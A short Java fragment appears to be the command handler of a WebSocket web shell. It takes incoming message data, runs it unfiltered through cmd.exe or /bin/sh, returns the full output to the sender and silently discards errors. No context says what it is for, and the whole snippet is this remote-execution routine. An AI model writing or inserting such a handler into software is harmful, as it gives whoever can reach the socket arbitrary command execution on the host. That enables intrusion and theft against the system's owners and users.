try {
    String command = new String(wsData.getBytes("ISO-8859-1"), "UTF-8");
    boolean windows = System.getProperty("os.name").toLowerCase().contains("win");
    ProcessBuilder builder = windows
        ? new ProcessBuilder("cmd.exe", "/c", command)
        : new ProcessBuilder("/bin/sh", "-c", command);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    InputStream stream = process.getInputStream();
    ByteArrayOutputStream buffer = new ByteArrayOutputStream();
    byte[] chunk = new byte[4096];
    int length;
    while ((length = stream.read(chunk)) != -1) {
        buffer.write(chunk, 0, length);
    }
    wsResponse = new String(buffer.toByteArray(), "ISO-8859-1");
} catch (Exception error) {
    wsResponse = "";
}
